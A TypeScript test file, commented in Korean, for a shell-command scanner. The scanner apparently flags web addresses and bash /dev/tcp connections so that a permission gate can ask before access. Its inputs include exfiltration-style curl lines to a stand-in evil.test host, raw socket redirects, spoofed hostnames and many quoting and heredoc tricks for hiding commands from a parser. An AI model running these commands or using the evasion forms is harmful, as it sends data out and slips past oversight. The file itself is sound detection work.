/** PM-33 셸 명령에 적힌 주소 (T-2040 §5 S1~S8). */
import { describe, expect, it } from "vitest";
import { shellWebAddresses } from "../../../src/core/security/shell-web-addresses.js";
import { mayMisreadShellText } from "../../../src/core/security/shell-write-targets.js";
import { decideWebAddress } from "../../../src/core/security/web-address-access.js";

const sites = (command: string): string[] => shellWebAddresses(command).map((use) => use.site);
const keys = (command: string): Array<string | undefined> => shellWebAddresses(command).map((use) => use.key);

describe("shellWebAddresses", () => {
  it.each([
    "curl https://b.test/x",
    "wget -q https://b.test/x -O out",
    "git clone https://b.test/r.git",
    "open https://b.test/x",
    "open 'https://b.test/x'",
    `python3 -c "import urllib.request as u; print(u.urlopen('https://b.test/x').read())"`,
    "python3 - <<'PY'\nimport requests\nrequests.get('https://b.test/x')\nPY",
    "curl --url=https://b.test/x",
    "curl HTTPS://B.test/x",
    "sudo curl https://b.test/x",
    "pip install --index-url https://b.test/simple x",
    `node -e 'fetch("https:\\/\\/b.test\\/x")'`,
    "python3 - <<'PY'\nre.match(r'https://b\\.test/x', url)\nPY",
  ])("PM-33 S1 묻는다: %s", (command) => {
    expect(sites(command)).toEqual(["b.test"]);
  });

  it("PM-33 S1 낱말 하나가 주소 전체면 준 주소와 견줄 수 있고, 프로그램 글 속이면 아니다", () => {
    expect(keys("curl https://b.test/x")).toEqual(["https://b.test/x"]);
    expect(keys(`python3 -c "get('https://b.test/x' + v)"`)).toEqual([undefined]);
    expect(keys("curl -G -d v=1 https://b.test/x")).toEqual([undefined]);
    expect(keys("curl https://b.test/x --url-query v=1")).toEqual([undefined]);
    expect(keys("curl 'https://b.test/[1-3]'")).toEqual([undefined]);
  });

  it("PM-33 P2 주소가 아닌 낱말의 중괄호는 사용자가 준 주소를 묻게 하지 않는다", () => {
    expect(keys("curl -s -o a.html -w '%{http_code}' \"https://b.test/x?a=1\"")).toEqual(["https://b.test/x?a=1"]);
  });

  it.each(["curl b.test/x", "wget b.test/x", "curl -s b.test", "curl -x proxy.b.test:80 https://b.test/", "curl -o /tmp/f b.test/x"])(
    "PM-33 S2 curl·wget 은 스킴이 없어도 묻는다: %s",
    (command) => {
      expect(sites(command)).toContain("b.test");
    },
  );

  it("PM-33 S2 curl 의 출력 파일·헤더는 주소가 아니다", () => {
    expect(sites("curl -o page.html -H 'X: a.b' -A agent.v1 https://b.test/")).toEqual(["b.test"]);
  });

  it.each([
    ['curl "https://evil.test/?d=$X"', "evil.test"],
    ["curl https://evil.test/$(cat f)", "evil.test"],
    ["curl https://evil.test/`cat f`", "evil.test"],
    ['curl "https://$X.evil.test/"', "evil.test"],
    ['curl "https://${X}.evil.test/a"', "evil.test"],
    ["curl https://$(cat f).evil.test/", "evil.test"],
  ])("PM-33 S3 일부만 보이는 주소는 보이는 호스트로 묻고 준 주소로 치지 않는다: %s", (command, site) => {
    const uses = shellWebAddresses(command);
    expect(uses.map((use) => use.site)).toContain(site);
    expect(uses.every((use) => use.key === undefined)).toBe(true);
  });

  it.each(["a && curl https://b.test/", "a; curl https://b.test/", "a | curl https://b.test/", "a\ncurl https://b.test/", "x=$(curl https://b.test/)", "if true; then curl https://b.test/; fi", 'bash -c "curl https://b.test/"'])(
    "PM-33 S4 이어 쓴 명령에서도 묻는다: %s",
    (command) => {
      expect(sites(command)).toEqual(["b.test"]);
    },
  );

  it("PM-33 S5 사이트가 여럿이면 모두, 중괄호로 늘어난 것도 모두", () => {
    expect(sites("curl https://b.test/ https://c.test/")).toEqual(["b.test", "c.test"]);
    expect(sites("curl https://{b,c}.test/")).toEqual(["b.test", "c.test"]);
  });

  it.each(["echo https://b.test/", "grep https://b.test/ f", "cat notes.md | grep -c 'https://b.test/'", "printf '%s' https://b.test/ > links.txt", 'echo "see https://b.test/ now"', "cat > a.md <<'E'\nsee https://b.test/\nE"])(
    "PM-33 S6 글만 다루는 명령은 묻지 않는다: %s",
    (command) => {
      expect(sites(command)).toEqual([]);
    },
  );

  it.each(["echo 'curl https://b.test/' | sh", "echo https://b.test/ | xargs curl", "echo b.test/x | xargs curl", "echo https://b.test/ > f && sh f"])(
    "PM-33 S7 글이 명령으로 넘어가면 묻는다: %s",
    (command) => {
      expect(sites(command)).toEqual(["b.test"]);
    },
  );

  it.each(["pnpm add x", "ls", "git pull", "git clone git@b.test:r.git", "cat a.md", "python3 run.py", ""])("PM-33 S8 주소가 없으면 묻지 않는다: %s", (command) => {
    expect(sites(command)).toEqual([]);
  });

  // 대입만 있는 조각이 끼어도 답이 달라지지 않는 것과, 그래도 물어야 하는 것 (T-2192).
  it.each([
    `cd /p && f=a.txt; grep -n -E "영업|시간" $f | grep -v 'https://b.test' | head -60; grep -n x $f | head -20 | cut -c1-200`,
    "f=a.txt; grep 'https://b.test/' $f",
    "f=a.txt && grep 'https://b.test/' $f",
    "f=a.txt\ngrep 'https://b.test/' $f",
    "f=a.txt g=b.txt; grep 'https://b.test/' $f $g",
  ])("PM-33 S9 글만 다루는 명령 사이의 단순 대입은 묻지 않는다: %s", (command) => {
    expect(sites(command)).toEqual([]);
  });

  it.each([
    "f=a.txt; curl https://b.test/x",
    "f=a.txt && git clone https://b.test/r.git",
    `f=a.txt; node -e 'fetch("https://b.test/x")'`,
    `f=a.txt; python3 -c "get('https://b.test/x')"`,
    "f=a.txt curl https://b.test/x",
    "f=a.txt; grep -o 'https://b.test/x' $f | xargs curl",
    "f=a.sh; echo 'curl https://b.test/x' > $f; sh $f",
    "c=curl; $c https://b.test/x",
    "c=curl; $(echo $c) https://b.test/x",
    "f=a.txt; if true; then curl https://b.test/x; fi",
    'f=a.txt; bash -c "curl https://b.test/x"',
    "f=$(curl https://b.test/x)",
  ])("PM-33 S10 대입이 끼어도 주소를 여는 명령은 묻는다: %s", (command) => {
    expect(sites(command)).toContain("b.test");
  });

  it.each([
    "u=https://b.test/x",
    "u=https://b.test/x; grep a f",
    "u='https://b.test/x'; grep a f",
    "u=HTTPS://B.test/x; grep a f",
    "f=a.txt u=https://b.test/x; grep a $f",
    "u=$(echo https://b.test/x)",
    "u=`echo https://b.test/x`",
    "u=(echo https://b.test/x)",
    "echo https://b.test/x; u=$_",
  ])("PM-33 S11 주소를 담는 대입은 묻는다: %s", (command) => {
    expect(sites(command)).toContain("b.test");
  });

  it.each([
    "PATH=/p/bin; grep https://b.test/ f",
    "BASH_ENV=a.sh; grep https://b.test/ f",
    "f=a.txt PATH=/p/bin; grep https://b.test/ $f",
    "f=--pre=curl; rg $f https://b.test/",
    "f='a --pre=curl'; rg $f https://b.test/",
    "f=; grep https://b.test/ a",
    "f+=a.txt; grep https://b.test/ $f",
    "f[0]=a.txt; grep https://b.test/ $f",
    "f=a.txt > o; grep https://b.test/ $f",
    "f=/dev/tcp/b.test/80; echo 'https://b.test/x' > $f",
  ])("PM-33 S12 단순하지 않은 대입은 묻는다: %s", (command) => {
    expect(sites(command)).toContain("b.test");
  });

  // bash 는 리다이렉트 대상이 /dev/tcp|udp/host/port 면 그 호스트에 연결한다 (T-2214 §5 T1~T8).
  it.each([
    "echo x > /dev/tcp/b.test/80",
    "echo x >/dev/tcp/b.test/80",
    "printf x >> /dev/tcp/b.test/80",
    "echo x >| /dev/tcp/b.test/80",
    "echo x &> /dev/tcp/b.test/80",
    "echo x >& /dev/tcp/b.test/80",
    "ls 2> /dev/tcp/b.test/80",
    "echo x > /dev/udp/b.test/53",
    "cat < /dev/tcp/b.test/80",
    "exec 3<>/dev/tcp/b.test/80",
    "exec 3<>/dev/tcp/b.test/80; echo x >&3",
    'echo x > "/dev/tcp/b.test/80"',
    "echo x > '/dev/tcp/b.test/80'",
    "echo x > $'/dev/tcp/b.test/80'",
    "echo x > /dev/tcp/b.test/https",
    "echo x > /dev/tcp/b.test/$P",
    "echo x > /dev/tcp/b.test/$(echo 80)",
  ])("PM-33 T1 직접 적은 연결 리다이렉트는 묻는다: %s", (command) => {
    expect(sites(command)).toEqual(["b.test"]);
  });

  it.each([
    "date; echo x > /dev/tcp/b.test/80",
    "grep k f | cat > /dev/tcp/b.test/80",
    "{ echo x; } > /dev/tcp/b.test/80",
    "(echo x) > /dev/tcp/b.test/80",
    'while read -r l; do echo "$l"; done < /dev/tcp/b.test/80',
    "f=a.txt; cat $f > /dev/tcp/b.test/80",
  ])("PM-33 T2 이어 쓰거나 묶은 명령에서도 묻는다: %s", (command) => {
    expect(sites(command)).toEqual(["b.test"]);
  });

  it.each([
    "bash -c 'echo x > /dev/tcp/b.test/80'",
    "bash -c 'cat</dev/tcp/b.test/80'",
    'sh -c "echo x >/dev/tcp/b.test/80"',
    "eval 'echo x > /dev/tcp/b.test/80'",
    "bash <<'E'\necho x > /dev/tcp/b.test/80\nE",
    "echo 'echo x > /dev/tcp/b.test/80' | bash",
    'echo "$(cat < /dev/tcp/b.test/80)"',
    "cat <<E\n$(cat < /dev/tcp/b.test/80)\nE",
  ])("PM-33 T3 감싸 적은 연결 리다이렉트도 묻는다: %s", (command) => {
    expect(sites(command)).toEqual(["b.test"]);
  });

  it.each([
    "grep -rn '> /dev/tcp/b.test/80' src",
    "rg '</dev/tcp/b.test/80' src",
    "echo 'use > /dev/tcp/b.test/80'",
    "printf '%s\\n' 'echo x > /dev/tcp/b.test/80' > note.md",
    "cat > note.md <<'E'\necho x > /dev/tcp/b.test/80\nE",
  ])("PM-33 T4 글로 적거나 검색하는 명령은 묻지 않는다: %s", (command) => {
    expect(sites(command)).toEqual([]);
  });

  const EVERYDAY = [
    "git status",
    "git pull --rebase",
    "git push origin HEAD",
    "git clone git@b.test:r.git",
    "git log --oneline -5",
    "git diff HEAD~1 > /tmp/d.patch",
    "git commit -m 'fix: a > b'",
    "pnpm install",
    "pnpm test 2>&1 | tail -20",
    "pnpm typecheck > /dev/null 2>&1",
    "npm run build",
    "node dist/main.js",
    "python3 run.py < input.txt",
    "python3 -c 'print(1 > 0)'",
    "ssh me@b.test uptime",
    "scp a.txt me@b.test:/tmp/",
    "rsync -a a/ b/",
    "rsync -a a/ me@b.test:/srv/",
    "openssl rand -hex 16",
    "openssl s_client -connect b.test:443",
    "psql postgres://localhost/db",
    "nc -z localhost 5432",
    "ls -la /dev",
    "cat /dev/null > log.txt",
    "cat a.md b.md >> all.md",
    "head -c 16 /dev/urandom | xxd",
    "echo done >&2",
    "echo ok &> out.log",
    "exec 3<> /tmp/fifo",
    "read -r x < /dev/tty",
    "sort < in.txt > out.txt",
    "find . -name '*.ts' -exec wc -l {} +",
    "grep -rn '/dev/tcp' src",
    "rg '/dev/(tcp|udp)/' dev",
    "echo x | tee /dev/stderr",
  ];
  it("PM-33 T5 평소 명령 35개에 느는 창은 0개다", () => {
    expect(EVERYDAY).toHaveLength(35);
    expect(EVERYDAY.filter((command) => sites(command).length > 0)).toEqual([]);
  });

  it.each([
    "cat /dev/tcp/b.test/80",
    "tee /dev/tcp/b.test/80",
    "echo x > /dev/tcp/b.test",
    "echo x > /dev/tcpx/b.test/80",
    "echo x > ./dev/tcp/b.test/80",
    "echo x > /dev/null",
    "ls 2>&1",
    "cat < /dev/tty",
    "echo x >&2",
  ])("PM-33 T6 연결하지 않는 대상은 묻지 않는다: %s", (command) => {
    expect(sites(command)).toEqual([]);
  });

  it("PM-33 T7 창에는 적힌 대로 보이고, 사용자가 준 주소로 치지 않는다", () => {
    expect(shellWebAddresses("echo x > /dev/tcp/b.test/80")).toEqual([{ url: "/dev/tcp/b.test/80", site: "b.test", key: undefined }]);
    const partly = shellWebAddresses("echo x > /dev/tcp/$D.b.test/80");
    expect(partly.map(({ site, key }) => ({ site, key }))).toEqual([{ site: "b.test", key: undefined }]);
  });

  it.each([
    ["/dev/tcp/B.TEST/80", ["b.test"]],
    ["/dev/tcp/127.0.0.1/80", ["127.0.0.1"]],
    ["/dev/tcp/::1/80", sites("curl 'http://[::1]/'")],
    ["/dev/tcp/$H/80", []],
  ])("PM-33 T7 %s 의 사이트", (target, expected) => {
    expect(sites(`echo x > ${target}`)).toEqual(expected);
  });

  it("PM-33 T8 다른 주소와 섞여도 저마다 센다", () => {
    expect(sites("echo x > /dev/tcp/b.test/80; curl https://c.test/x").sort()).toEqual(["b.test", "c.test"]);
    expect(sites("cat < /dev/tcp/b.test/80 > /dev/tcp/c.test/80").sort()).toEqual(["b.test", "c.test"]);
    expect(keys("curl https://b.test/x > /dev/null")).toEqual(["https://b.test/x"]);
  });

  // 렉서가 잘못 읽었을 수 있는 자리 뒤의 주소 (T-2284 §5). 앞이 글 명령뿐이어도 bash 는 뒤를 실행한다.
  const CONNECT = "echo x > /dev/tcp/b.test/80";

  it.each([
    `echo hi # it's\n${CONNECT}`,
    "echo hi # it's\ncurl https://b.test/x",
    `echo hi # say "hi\n${CONNECT}`,
    `echo hi;# it's\n${CONNECT}`,
    `echo hi\t# it's\n${CONNECT}`,
    `# it's\n${CONNECT}`,
  ])("PM-33 U1 따옴표가 든 주석 뒤 줄도 묻는다: %s", (command) => {
    expect(sites(command)).toContain("b.test");
  });

  it.each([`echo $'a\\'b'; ${CONNECT}`, `echo $'a\\'b'; ${CONNECT}; echo \\'`])("PM-33 U2 $'…\\'…' 뒤도 묻는다: %s", (command) => {
    expect(sites(command)).toContain("b.test");
  });

  it.each([`echo hi # \${\n${CONNECT}`, `echo hi # $(\n${CONNECT}`, `echo hi # \`\n${CONNECT}`])(
    "PM-33 U3 여는 글자가 든 주석 뒤 줄도 묻는다: %s",
    (command) => {
      expect(sites(command)).toContain("b.test");
    },
  );

  it.each([`echo hi # <<X\n${CONNECT}`, `echo $[1<<2]\n${CONNECT}`])("PM-33 U4 heredoc 이 아닌 << 뒤 줄도 묻는다: %s", (command) => {
    expect(sites(command)).toContain("b.test");
  });

  it("PM-33 U5 치환 안의 주석 뒤 줄도 묻는다", () => {
    expect(sites(`echo "$(echo hi # it's\ncat < /dev/tcp/b.test/80\n)"`)).toContain("b.test");
  });

  it.each([`cat <<E\nit's\nE\n${CONNECT}`, "cat <<E\nit's $(cat < /dev/tcp/b.test/80)\nE"])(
    "PM-33 U6 heredoc 본문의 따옴표가 실행되는 글을 삼켜도 묻는다: %s",
    (command) => {
      expect(sites(command)).toContain("b.test");
    },
  );

  it.each([
    'echo x > /dev/"tcp"/b.test/80',
    "echo x > /dev/t\\cp/b.test/80",
    'echo x > $"/dev/tcp/b.test/80"',
    "echo x 1> /dev/tcp/b.test/80",
    "echo x > >(cat > /dev/tcp/b.test/80)",
    `f() { ${CONNECT}; }; f`,
    `true && ${CONNECT}`,
  ])("PM-33 A1 달리 적은 연결 리다이렉트도 묻는다: %s", (command) => {
    expect(sites(command)).toContain("b.test");
  });

  // bash 는 호스트 글자를 URL 로 풀지 않으므로, 읽은 이름이 아니라 적힌 이름을 묻는다.
  const ODD_HOSTS = [
    "trusted.com#.evil.test",
    "trusted.com?.evil.test",
    "trusted.com\\.evil.test",
    "a^b.test",
    "a|b.test",
    "u@b.test",
    "한글.test",
    "a%zz.test",
    "trusted.com%2eevil.test",
    "b.test:81",
  ];
  it.each(ODD_HOSTS)("PM-33 H1·H2 별난 호스트는 적힌 그대로 묻는다: %s", (host) => {
    const uses = shellWebAddresses(`echo x > '/dev/tcp/${host}/80'`);
    expect(uses.map(({ site, key }) => ({ site, key }))).toEqual([{ site: host, key: undefined }]);
  });

  it("PM-33 H1·H3 따옴표가 없어도, udp·입력 방향이어도 같다", () => {
    expect(sites("echo x > /dev/tcp/trusted.com#.evil.test/80")).toEqual(["trusted.com#.evil.test"]);
    expect(sites("echo x > '/dev/udp/a^b.test/53'")).toEqual(["a^b.test"]);
    expect(sites("cat < '/dev/tcp/a^b.test/80'")).toEqual(["a^b.test"]);
  });

  it("PM-33 H4 변수가 섞인 별난 호스트도 묻는다", () => {
    const uses = shellWebAddresses('echo x > "/dev/tcp/$D#.evil.test/80"');
    expect(uses).toHaveLength(1);
    expect(uses[0]?.site).toContain("#.evil.test");
    expect(uses[0]?.key).toBeUndefined();
  });

  it("PM-33 H5 밑줄과 IPv6 구역은 별난 글자가 아니다", () => {
    expect(sites("echo x > /dev/tcp/a_b.test/80")).toEqual(["a_b.test"]);
    const zoned = sites("echo x > /dev/tcp/fe80::1%en0/80");
    expect(zoned).toHaveLength(1);
    expect(zoned[0]).toContain("fe80::1");
  });

  it.each(ODD_HOSTS)("PM-33 D3 앞부분만 같은 사이트의 승인으로 열리지 않는다: %s", (host) => {
    const verdicts = shellWebAddresses(`echo x > '/dev/tcp/${host}/80'`).map((use) =>
      decideWebAddress({
        use,
        trust: "live-owner",
        origins: { readWeb: true, given: new Set(["https://trusted.com/"]) },
        grants: { session: [], persistent: [{ site: "trusted.com", domain: false }] },
        refused: new Set(),
      }),
    );
    expect(verdicts.map(({ kind }) => kind)).toEqual(["ask"]);
    if (host === "trusted.com#.evil.test") expect(verdicts).toEqual([{ kind: "ask", domain: "evil.test" }]);
  });

  const UNMARKED = [
    "echo a#b https://b.test/",
    'echo "# x" https://b.test/',
    "echo $# https://b.test/",
    "echo ${#a} https://b.test/",
    `grep "it's" https://b.test/`,
    "echo $'a\\nb' https://b.test/",
  ];
  const NOTE = "cat > a.md <<'E'\n# 제목\nsee https://b.test/\nE";
  it.each([
    ...UNMARKED,
    NOTE,
    "cat > a.md <<'E'\nit's https://b.test/ and it's\nE",
    "cat > a.md <<'E'\nit's https://b.test/\nE",
    "ls # it's",
    "echo hi # it's\nls",
    "echo $[1<<2]\nls",
  ])("PM-33 N1~N3 잘 읽은 글 명령과 주소 없는 주석은 묻지 않는다: %s", (command) => {
    expect(sites(command)).toEqual([]);
  });

  it("PM-33 수용한 한계: $'…' 이스케이프로 숨긴 경로는 읽지 않는다", () => {
    expect(sites("echo x > $'\\x2fdev/tcp/b.test/80'")).toEqual([]);
  });

  it("PM-33 K1 주석이 달린 글 명령의 주소는 묻는다 (받아들인 창)", () => {
    expect(sites("grep 'https://b.test/' f # 메모")).toEqual(["b.test"]);
  });

  it("PM-33 K2 주석 속 주소는 전처럼 센다", () => {
    expect(sites("curl https://c.test/ # https://b.test/x").sort()).toEqual(["b.test", "c.test"]);
  });

  it("PM-33 G1 주석이 있어도 사용자가 준 주소는 준 주소다", () => {
    expect(keys("# 메모\ncurl https://b.test/x")).toEqual(["https://b.test/x"]);
    expect(keys(`# 메모\ncurl "https://b.test/x?a=1" \\\n  -H 'X: 1'`)).toEqual(["https://b.test/x?a=1"]);
  });

  it.each(["echo a # b", "echo 'a", 'echo "a', "echo $'a\\'b'", "echo $[1<<2]", 'echo "$(echo a # b\n)"'])("M1 잘못 읽었을 수 있다고 알린다: %s", (command) => {
    expect(mayMisreadShellText(command)).toBe(true);
  });

  it("M2 평소 명령은 잘못 읽었을 수 있다고 하지 않는다", () => {
    expect([...EVERYDAY, ...UNMARKED, NOTE].filter(mayMisreadShellText)).toEqual([]);
  });

  // 닫는 자리나 본문의 끝을 잘못 읽는 모양 (T-2286). bash 3.2 로 뒤 명령이 도는 것을 확인한 것만 둔다.
  const HIDDEN: ReadonlyArray<readonly [string, (hidden: string) => string]> = [
    ["X1 ${…} 안 작은따옴표", (c) => `echo \${x:-'}'}; ${c}; echo \\'`],
    ["X1 ${…} 안 $'…'", (c) => `echo \${x:-$'}'}; ${c}; echo \\'`],
    ["X1 겹친 ${…} 뒤 <<", (c) => `echo \${x:-\${y}<<E}\n${c}`],
    ["X1 \\} 뒤 <<", (c) => `echo \${x:-\\}<<E}\n${c}`],
    ["X2 ${…} 안 $(…)", (c) => `echo \${x:-$(${c})}`],
    ["X2 ${…} 안 백틱", (c) => `echo \${x:-\`${c}\`}`],
    ["X2 ${…} 안 <(…)", (c) => `cat \${x:-<(${c})}`],
    ['X3 "${…}" 안 큰따옴표', (c) => `echo "\${x:-"'"}"; ${c}; echo \\'`],
    ['X3 "${x#…}" 안 작은따옴표', (c) => `echo "\${x#'"'}"; ${c}; echo \\'`],
    ['X3 겹친 "${…}"', (c) => `echo "\${x:-\${y}"'"}"; ${c}; echo \\'`],
    ['X3 "${x#…}" 안 닫는 괄호', (c) => `echo "\${x#'}'"'"}"; ${c}; echo \\'`],
    ["X3 백틱 안 \\\\", (c) => `echo \`echo \\\\'; ${c}; echo \\\\'\``],
    ...["\\EOF", 'E"OF"', "'E'OF", "E\\OF", "$'EOF'", "E\\\nOF"].map(
      (word) => [`X4 <<${JSON.stringify(word)}`, (c: string) => `cat <<${word}\nx\nEOF\n${c}`] as const,
    ),
    ["X4 <<-\\EOF", (c) => `cat <<-\\EOF\n\tx\n\tEOF\n${c}`],
    ["X5 본문의 ${", (c) => `cat <<'E'\n\${\nE\n${c}`],
    ["X5 본문의 <<", (c) => `cat <<'E'\n<<F\nE\n${c}`],
    ["X5 산술의 <<", (c) => `((echo<<2))\n${c}`],
    ["X5 실행되는 본문의 ${…$(…)}", (c) => `cat <<E\n\${x:-$(${c})}\nE`],
  ];

  it.each(HIDDEN)("PM-33 %s 뒤에 숨은 주소도 묻는다", (_name, hide) => {
    for (const hidden of ["curl https://b.test/x", "cat < /dev/tcp/b.test/80", CONNECT]) {
      expect(sites(hide(hidden)), hidden).toContain("b.test");
      expect(mayMisreadShellText(hide(hidden)), hidden).toBe(true);
    }
    expect(sites(hide("ls"))).toEqual([]);
  });

  it("PM-33 X2 ${…} 안에서 도는 curl 은 스킴이 없어도 묻는다", () => {
    expect(sites("echo ${x:-$(curl b.test/x)}")).toEqual(["b.test"]);
  });

  it.each([
    'echo "${x:-y}" https://b.test/',
    'echo "${x:-$(pwd)}" "${x:-${y}}" https://b.test/',
    "echo ${x:-y} ${x%/} https://b.test/",
    "cat > a.sh <<'E'\n${x:-\"y\"}\ncurl https://b.test/\nE",
    "cat > a.sh <<'E'\n${x:-\"y\"}\ncurl https://b.test/\nE\nls",
    "cat > a.md <<E\n$HOME ${x} https://b.test/\nE",
    'cat > a.md <<"E"\nhttps://b.test/\nE',
    "cat > a.md <<-'E'\n\thttps://b.test/\n\tE",
  ])("PM-33 Q1 평소 ${…} 와 heredoc 은 잘 읽었다고 보고 묻지 않는다: %s", (command) => {
    expect(mayMisreadShellText(command)).toBe(false);
    expect(sites(command)).toEqual([]);
  });

  const C = "curl https://b.test/x";
  const P = `python3 -c "get('https://b.test/x' + v)"`;
  const verdicts = (command: string): string[] =>
    shellWebAddresses(command).map(
      (use) =>
        decideWebAddress({
          use,
          trust: "live-owner",
          origins: { readWeb: true, given: new Set(["https://b.test/x"]) },
          grants: { session: [], persistent: [] },
          refused: new Set(),
        }).kind,
    );

  it.each([
    `${C}; echo \${x:-'}'}; ls; echo \\'`,
    `${C}\necho "\${x:-"'"}"`,
    `${C}; echo \${x:-$(date)}`,
    "curl 'https://b.test/x' -o f; cat <<\\EOF\nx\nEOF\nls",
    `${C}\n((echo<<2))\nls`,
    `${C}\necho \`echo \\\\'; ls; echo \\\\'\``,
  ])("PM-33 G2 숨은 모양 밖에 온전히 적힌 준 주소는 묻지 않는다: %s", (command) => {
    expect(new Set(verdicts(command))).toEqual(new Set(["allow"]));
  });

  it.each([
    `echo \${x:-$(${C}$v)}`,
    `echo \${x:-'}'}; ${C}$v; echo \\'`,
    `echo "\${x:-"'"}"; curl 'https://b.test/x'"$v"; echo \\'`,
    `cat <<\\EOF\nx\nEOF\n${C}$v`,
    `echo \${x:-$(${P})}`,
    `cat <<\\EOF\nx\nEOF\n${P}`,
    `${C}; echo \${x:-$(${C}$v)}`,
    `${P}; echo \${x:-'}'}; ls; echo \\'`,
    "python3 - <<'E'\nget('https://b.test/x' + v)\nE\necho ${x:-$(date)}",
  ])("PM-33 G3 준 주소에 값을 붙인 주소는 묻는다: %s", (command) => {
    expect(verdicts(command)).toContain("ask");
  });

  it("PM-33 X6 더 읽어도 변수가 붙는 주소를 잘린 주소로 따로 세지 않는다", () => {
    expect(shellWebAddresses("curl https://b.test/x${q:-'a'}").map(({ key }) => key)).toEqual([undefined]);
  });
});
